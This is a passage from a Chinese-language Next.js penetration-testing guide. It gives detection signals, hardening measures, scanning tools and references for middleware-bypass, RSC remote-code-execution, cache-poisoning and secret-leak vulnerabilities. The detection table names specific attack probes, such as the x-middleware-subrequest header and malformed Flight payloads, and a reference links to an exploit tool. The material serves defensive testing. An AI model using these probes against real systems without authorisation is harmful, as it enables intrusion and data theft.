- 该条目不声称已经发生数据泄露；测试时不要把“可能存在缓存策略问题”写成“已泄露”。

---

# 0x0A 防御与工具

## A.1 检测

| 检测面 | 信号与命令 | 判读 |
|--------|-----------|------|
| 静态导出路由 | `curl -s http://target/ \| grep -oE '"buildId":"[^"]+"'`，再取 `_buildManifest.js` | 能枚举 Pages Router 页面路由；404 或空清单表示不可用，不能直接判定为非静态导出 |
| middleware 绕过 | 正常请求的 307/401/403 基线 vs 带 `x-middleware-subrequest` 的响应 | 200 且包含受保护数据才算成功；仅状态码变化不算 |
| 备用 URL | 无 Cookie 请求 `.rsc`、`.segments/...segment.rsc`、`/_next/data/<buildId>/<route>.json`（无 locale） | 200 且含 `pageProps`/RSC 数据才算绕过 |
| RSC RCE | 畸形 Flight payload；`react2shell-scanner --safe-check` | `500` + `E{"digest"` 提示脆弱；`200/400` 提示已修复 |
| RSC DoS/源码泄露 | 畸形 Flight payload 观察超时/500 | 与已修复构建的 400/200 对比 |
| RSC 缓存投毒 | `Accept: text/x-component` 预热后普通请求 | 返回 Flight JSON 而非 HTML 则可投毒 |
| SXSS | `Rsc: 1` + `Content-Type: text/html`；观察 `Vary: Rsc`、缓存状态、`__PAGE__` 反射 | 需要 CDN 命中与跨用户检索键 |
| Server Actions | 代理历史中的 `Next-Action`；JS chunk/source map | 建立哈希↔函数名字典，继续测授权 |
| 配置泄露 | 客户端 bundle/source map 搜索密钥、`SECRET_`、连接串 | 命中后确认是否可用的真实凭据 |
| CORS | `Origin` 反射、`Access-Control-Allow-Credentials: true`、`Vary: Origin` | 结合 preflight 与授权判断影响 |

## A.2 加固

| 措施 | 理由 |
|------|------|
| 升级 Next.js 与 `react-server-dom-*` 到公告给出的修复版本 | 修复 CVE-2025-29927、CVE-2025-55182/55183/55184/67779、CVE-2025-49005、CVE-2024-46982 等 |
| 不把 middleware 当作唯一鉴权点；在页面、Route Handler、Server Action 内再次授权 | middleware 可被绕过或覆盖不全 |
| 收紧 `config.matcher`，同时覆盖 HTML、`.rsc`、data JSON 与预取变体 | 防止备用 URL 绕过 |
| 重定向目标使用 allowlist 或只允许相对路径 | 防止开放重定向 |
| 秘密不放进 `next.config.js` 的 `env`，不加 `NEXT_PUBLIC_` 前缀，服务端模块加 `server-only` | 防止客户端 bundle 泄露 |
| 收紧 `images.remotePatterns` 的协议、主机、路径与查询 | 防止优化器被用作服务端请求面 |
| 生产环境关闭 `productionBrowserSourceMaps`，或严格限制 `.map` 可访问性 | 减少 Server Action 名称与源码泄露 |
| 设置强 CSP，不使用 `default-src *`、`unsafe-inline`、`unsafe-eval` | 降低 XSS 影响；上述 headers 示例不能照搬 |
| CORS 使用明确来源白名单；带凭据时回显具体 Origin 并设置 `Vary: Origin` | 防止任意源读取 |
| 对 RSC/HTML 变体设置正确的 `Vary` 与 CDN 缓存键分区；测试后 purge | 防止 RSC 缓存投毒与 SXSS |
| 服务端规范化并校验下载/文件路径；拒绝含 `..` 的输入 | 防止 CSPT 与路径穿越 |
| 对 Route Handler/API Route 做方法与输入校验，默认拒绝未使用方法 | 减少攻击面 |

## A.3 工具

- **Nuclei**：`http/cves/2025/CVE-2025-29927.yaml` 模板，用于比较正常响应与带 `x-middleware-subrequest` 的响应。<sup>[23]</sup>
- **NextjsServerActionAnalyzer**：Burp 扩展，挖掘 JS chunk、解析 source map、建立哈希↔函数名字典并生成 Repeater 请求。<sup>[2]</sup>
- **react2shell-scanner**：CVE-2025-55182 的远程检测工具，支持默认 RCE 模式、`--safe-check` 与 WAF/Windows 开关。<sup>[6]</sup>
- **curl / Burp Suite**：手工验证静态导出、middleware 绕过、缓存变体与 SXSS 的最小工具集。

---

## 参考资料

- [1] [Pentesting Next.js Server Actions — A Burp Extension for Hash-to-Function Mapping](https://www.adversis.io/blogs/pentesting-next-js-server-actions)
- [2] [NextjsServerActionAnalyzer (Burp extension)](https://github.com/Adversis/NextjsServerActionAnalyzer)
- [3] [CVE-2025-55182 React Server Components Remote Code Execution Exploit Tool](https://github.com/Spritualkb/CVE-2025-55182-exp)
- [4] [CVE-2025-55182 & CVE-2025-66478 React2Shell – All You Need to Know](https://jfrog.com/blog/2025-55182-and-2025-66478-react2shell-all-you-need-to-know/)
- [5] [0xdf – HTB Previous (Next.js middleware bypass, static export recon, NextAuth config leak)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [6] [assetnote/react2shell-scanner](https://github.com/assetnote/react2shell-scanner)
- [7] [Next.js Security Update: December 11, 2025 (CVE-2025-55183/55184/67779)](https://nextjs.org/blog/security-update-2025-12-11)
- [8] [GHSA-r2fc-ccr8-96c4 / CVE-2025-49005: App Router cache poisoning](https://github.com/advisories/GHSA-r2fc-ccr8-96c4)
- [9] [Re:CACHE - Excessive Reflection, Type Confusion, and 0-Click SXSS on Next.js](https://zhero-web-sec.github.io/research-and-things/re-cache-excessive-reflection-type-confusion-and-0-click-sxss-on-nextjs)
- [10] [MDN: Refresh header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Refresh)
- [11] [Next.js proxy matcher docs](https://nextjs.org/docs/app/api-reference/file-conventions/proxy)
- [12] [Next.js Route Handlers](https://nextjs.org/docs/app/getting-started/route-handlers)
- [13] [Next.js Server and Client Components: preventing environment poisoning](https://nextjs.org/docs/app/getting-started/server-and-client-components#preventing-environment-poisoning)
- [14] [Next.js environment variables and next.config.js env](https://nextjs.org/docs/pages/api-reference/config/next-config-js/env)
- [15] [Next.js Image Component: remote patterns](https://nextjs.org/docs/app/api-reference/components/image#remotepatterns)
- [16] [Next.js advisory - middleware bypass via segment-prefetch routes](https://github.com/vercel/next.js/security/advisories/GHSA-267c-6grr-h53f)
- [17] [Next.js advisory - incomplete Turbopack middleware fix](https://github.com/vercel/next.js/security/advisories/GHSA-26hh-7cqf-hhc6)
- [18] [Next.js advisory - locale-less Pages Router data route bypass](https://github.com/vercel/next.js/security/advisories/GHSA-36qx-fr4f-26g5)
- [19] [Next.js advisory - dynamic route parameter normalization bypass](https://github.com/vercel/next.js/security/advisories/GHSA-492v-c6pp-mqqv)
- [20] [Next.js CDN caching guide](https://nextjs.org/docs/app/guides/cdn-caching)
- [21] [Next.js advisory - RSC response cache poisoning](https://github.com/vercel/next.js/security/advisories/GHSA-wfc6-r584-vfw7)
- [22] [Next.js advisory - middleware redirect cache poisoning through x-nextjs-data](https://github.com/vercel/next.js/security/advisories/GHSA-3g8h-86w9-wvmq)
- [23] [ProjectDiscovery Nuclei template - Next.js middleware bypass](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2025/CVE-2025-29927.yaml)
- [24] [CVE-2024-46982 / GHSA-gp8f-8m3g-qvj9](https://github.com/vercel/next.js/security/advisories/GHSA-gp8f-8m3g-qvj9)
